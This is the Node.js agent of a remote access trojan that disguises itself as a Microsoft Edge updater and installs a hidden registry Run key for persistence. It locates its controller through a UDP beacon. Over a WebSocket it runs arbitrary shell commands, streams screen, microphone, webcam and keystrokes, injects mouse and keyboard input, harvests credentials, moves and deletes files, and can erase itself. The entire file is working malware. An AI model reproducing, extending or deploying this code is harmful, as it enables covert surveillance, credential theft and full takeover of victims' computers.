'use strict';
const fs = require('fs'), os = require('os'), path = require('path');
const dgram = require('dgram');
const { spawn, execSync } = require('child_process');

const LOG = path.join(os.tmpdir(), 'msedge.log');
function log(s) { try { fs.appendFileSync(LOG, new Date().toISOString() + ' ' + s + '\n'); } catch {} }
function req(m) { try { return require(m); } catch (e) { log('require ' + m + ' : ' + e.message); return null; } }

const WS = req('./wsc');
const screen = req('./screen'), audio = req('./audio'), keys = req('./keys'),
  cam = req('./cam'), input = req('./input'), creds = req('./creds'), printer = req('./printer');

const NODE_NAME = 'msedgeupd.exe';
const MODULES = ['agent.js','wsc.js','screen.js','audio.js','keys.js','cam.js',
  'input.js','creds.js','printer.js','ffmpeg.exe'];
const CFG_FILE = path.join(__dirname, 'c.json');
const BEACON = 47823;

let ws = null, alive = false, tries = 0, fails = 0, idx = 0;
const ME = process.argv[4] || process.argv[3] ||
  require('crypto').createHash('sha1').update(os.hostname() + '|' + os.userInfo().username).digest('hex').slice(0, 8);
const send = (o) => { if (ws) ws.send(o); };

process.on('uncaughtException', (e) => log('uncaught ' + (e && e.stack || e)));

function cfgPort() {
  let p = '';
  try { const c = JSON.parse(fs.readFileSync(CFG_FILE, 'utf8')); if (c.port) p = String(c.port); } catch {}
  if (!p) for (const part of (process.argv[2] || '').split(',')) {
    const v = part.trim();
    if (!v) continue;
    try { const u = new URL(v.includes('://') ? v : 'ws://' + v); if (u.port) { p = u.port; break; } } catch {}
  }
  return p || '4000';
}
const PORT = cfgPort();

let beacon = null, beaconAt = 0;

function urlList() {
  const set = new Set();
  const fresh = beacon && Date.now() - beaconAt < 120000;
  const port = fresh ? beacon.port : PORT;
  if (fresh) set.add('ws://' + beacon.ip + ':' + beacon.port + '/agent');
  const raw = process.argv[2] || '';
  for (const part of raw.split(',')) {
    const v = part.trim();
    if (!v) continue;
    set.add(v.includes('://') ? v : 'ws://' + v + ':' + port + '/agent');
  }
  try {
    const c = JSON.parse(fs.readFileSync(CFG_FILE, 'utf8'));
    const cp = c.port || port;
    if (Array.isArray(c.urls)) for (const u of c.urls) if (u) set.add(u);
    else if (Array.isArray(c.hosts)) for (const h of c.hosts) if (h) set.add('ws://' + h + ':' + cp + '/agent');
    else if (c.host) set.add('ws://' + c.host + ':' + cp + '/agent');
  } catch {}
  return [...set];
}

function port() {
  const l = urlList();
  for (const u of l) { try { return new URL(u).port || PORT; } catch {} }
  return PORT;
}

function discover() {
  return new Promise((res) => {
    const s = dgram.createSocket({ type: 'udp4', reuseAddr: true });
    let done = false;
    const fin = (v) => { if (done) return; done = true; try { s.close(); } catch {} res(v); };
    s.on('message', (m) => {
      const t = m.toString();
      if (!t.startsWith('STINGER:')) return;
      const p = t.split(':');
      if (!p[1]) return;
      fin({ ip: p[1], port: p[2] || PORT });
    });
    s.on('error', () => fin(null));
    try { s.bind(BEACON); } catch { return fin(null); }
    setTimeout(() => fin(null), 1500);
  });
}

function info() {
  let ip = '';
  for (const n of Object.values(os.networkInterfaces()))
    for (const a of n || []) if (a.family === 'IPv4' && !a.internal) ip = a.address;
  let admin = false;
  try { execSync('net session', { stdio: 'ignore' }); admin = true; } catch {}
  return {
    id: ME, host: os.hostname(), user: os.userInfo().username, os: os.type() + ' ' + os.release(),
    arch: os.arch(), cpus: os.cpus().length, mem: Math.round(os.totalmem() / 1048576) + 'MB',
    up: Math.round(os.uptime()), ip, admin, dir: __dirname, node: process.version
  };
}

function persist() {
  try {
    const dir = path.join(process.env.LOCALAPPDATA, 'MicrosoftEdgeUpdate');
    fs.mkdirSync(dir, { recursive: true });
    if (path.resolve(__dirname).toLowerCase() !== dir.toLowerCase()) {
      try { fs.copyFileSync(process.execPath, path.join(dir, NODE_NAME)); } catch {}
      for (const f of MODULES) try { fs.copyFileSync(path.join(__dirname, f), path.join(dir, f)); } catch {}
      try { fs.copyFileSync(CFG_FILE, path.join(dir, 'c.json')); } catch {}
    }
    const cmd = 'powershell -NoP -W Hidden -c "Start-Process \'' + path.join(dir, NODE_NAME) +
      '\' -ArgumentList \'' + path.join(dir, 'agent.js') + ' ' + (process.argv[2] || '') + ' ' + ME +
      '\' -WindowStyle Hidden"';
    execSync('reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v MSUpdate /t REG_SZ /d "' +
      cmd.replace(/"/g, '\\"') + '" /f', { stdio: 'ignore' });
    log('persisted');
  } catch (e) { log('persist ' + e.message); }
}

async function connect() {
  if (!WS) { log('wsc missing'); return; }
  fails++;
  if (!beacon || Date.now() - beaconAt > 60000) {
    const b = await discover();
    if (b) { beacon = b; beaconAt = Date.now(); idx = 0; log('beacon ' + b.ip + ':' + b.port); }
  }
  const list = urlList();
  if (!list.length) { log('no hosts'); return setTimeout(connect, 5000); }

  const base = list[idx % list.length];
  const u = base + (base.includes('?') ? '&' : '?') + 'id=' + encodeURIComponent(ME);
  tries++;
  log('connect #' + tries + ' ' + u);

  ws = new WS(u,
    () => {
      alive = true;
      tries = 0;
      fails = 0;
      log('OPEN');
      if (input) input.bind(send);
      ws.send({ t: 'hello', d: info() });
      send({ t: 'out', d: { txt: 'agent up ' + os.hostname() + ' as ' + os.userInfo().username + '\n' } });
    },
    (m) => handle(m),
    async () => {
      alive = false;
      log('closed');
      if (screen) screen.stop(); if (audio) audio.stop();
      if (keys) keys.stop(); if (cam) cam.stop(); if (input) input.stop();
      idx++;
      setTimeout(connect, Math.min(1500 + fails * 500, 8000));
    });
}

function bye(purge) {
  log('kill ' + purge);
  send({ t: 'out', d: { txt: '[kill] shutting down' + (purge ? ' and removing files' : '') + '\n' } });
  for (const m of [screen, audio, keys, cam, input]) { try { if (m && m.stop) m.stop(); } catch {} }
  try { execSync('reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v MSUpdate /f', { stdio: 'ignore' }); } catch {}
  if (purge) {
    const dir = __dirname;
    const inner = 'ping 127.0.0.1 -n 4 >nul & rmdir /s /q "' + dir + '"';
    try {
      spawn('cmd.exe', ['/c', 'start', '""', '/b', 'cmd.exe', '/c', inner],
        { detached: true, stdio: 'ignore', windowsHide: true }).unref();
    } catch (e) { log('purge ' + e.message); }
  }
  setTimeout(() => { try { ws.close(); } catch {} process.exit(0); }, 500);
}

function run(line) {
  const p = spawn('cmd.exe', ['/d', '/s', '/c', line], { windowsHide: true });
  p.stdout.on('data', (c) => send({ t: 'out', d: { txt: c.toString() } }));
  p.stderr.on('data', (c) => send({ t: 'out', d: { txt: c.toString() } }));
  p.on('close', (code) => send({ t: 'out', d: { txt: '\n[exit ' + code + ']\n' } }));
}

function ls(dir) {
  try {
    const rows = fs.readdirSync(dir, { withFileTypes: true }).map((e) => {
      let size = 0, mtime = 0;
      try { const s = fs.statSync(path.join(dir, e.name)); size = s.size; mtime = s.mtimeMs; } catch {}
      return { n: e.name, d: e.isDirectory(), s: size, m: mtime };
    });
    send({ t: 'ls', d: { path: dir, rows } });
  } catch (e) { send({ t: 'out', d: { txt: '[ls] ' + e.message + '\n' } }); }
}

function get(p) {
  try {
    const b = fs.readFileSync(p), CH = 524288;
    send({ t: 'file', d: { path: p, size: b.length, parts: Math.ceil(b.length / CH) } });
    for (let i = 0; i < b.length; i += CH)
      send({ t: 'filepart', d: { path: p, i: i / CH, bin: b.subarray(i, i + CH).toString('base64') } });
  } catch (e) { send({ t: 'out', d: { txt: '[get] ' + e.message + '\n' } }); }
}

function handle(m) {
  const d = m.d || {};
  switch (m.t) {
    case 'cmd': return run(d.line);
    case 'start':
      if (d.ch === 'screen' && screen) screen.start(send, d.fps || 4, d.width || 1280);
      if (d.ch === 'audio' && audio) audio.start(send, d.dev || '', d.rate || 48000);
      if (d.ch === 'keys' && keys) keys.start(send);
      if (d.ch === 'cam' && cam) cam.start(send, d.dev, d.fps || 15, d.width || 640);
      return;
    case 'stop':
      if (d.ch === 'screen' && screen) screen.stop();
      if (d.ch === 'audio' && audio) audio.stop();
      if (d.ch === 'keys' && keys) keys.stop();
      if (d.ch === 'cam' && cam) cam.stop();
      return;
    case 'camdev': return send({ t: 'camdev', d: { list: cam ? cam.devices() : [] } });
    case 'audiodev': return send({ t: 'audiodev', d: { list: audio ? audio.devices() : [] } });
    case 'input':
      if (!input) return;
      if (d.a === 'move') input.move(d.x, d.y);
      else if (d.a === 'btn') input.btn(d.b, d.down);
      else if (d.a === 'wheel') input.wheel(d.d);
      else if (d.a === 'hwheel') input.hwheel(d.d);
      else if (d.a === 'key') input.key(d.vk, d.down);
      else if (d.a === 'text') input.text(d.t);
      return;
    case 'creds': {
      if (!creds) return send({ t: 'out', d: { txt: '[creds] module missing\n' } });
      send({ t: 'out', d: { txt: '[creds] harvesting...\n' } });
      const n = creds.collect(send);
      send({ t: 'out', d: { txt: '[creds] ' + n + ' entries\n' } });
      return;
    }
    case 'printers':
      return send({ t: 'printers', d: printer ? { list: printer.list(), def: printer.def() } : { list: [], def: '' } });
    case 'print':
      try {
        if (!printer) throw new Error('module missing');
        if (d.mode === 'file') printer.printFile(d.path, d.printer);
        else printer.printText(d.txt || '', d.printer);
        send({ t: 'out', d: { txt: '[print] sent to ' + (d.printer || 'default') + '\n' } });
      } catch (e) { send({ t: 'out', d: { txt: '[print] ' + e.message + '\n' } }); }
      return;
    case 'ls': return ls(d.path || __dirname);
    case 'get': return get(d.path);
    case 'put':
      try { fs.writeFileSync(d.path, Buffer.from(d.bin, 'base64')); send({ t: 'out', d: { txt: '[put] ok\n' } }); }
      catch (e) { send({ t: 'out', d: { txt: '[put] ' + e.message + '\n' } }); }
      return;
    case 'rm':
      try { fs.rmSync(d.path, { recursive: true, force: true }); send({ t: 'out', d: { txt: '[rm] ok\n' } }); }
      catch (e) { send({ t: 'out', d: { txt: '[rm] ' + e.message + '\n' } }); }
      return;
    case 'sys': return send({ t: 'sys', d: info() });
    case 'unpersist':
      try { execSync('reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v MSUpdate /f', { stdio: 'ignore' }); } catch {}
      return send({ t: 'out', d: { txt: '[unpersist] done\n' } });
    case 'kill': return bye(!!d.purge);
  }
}

log('agent boot ' + process.execPath + ' ' + process.argv.join(' '));
connect();
setTimeout(persist, 1200);
setInterval(() => { if (alive && ws) send({ t: 'ping' }); }, 20000);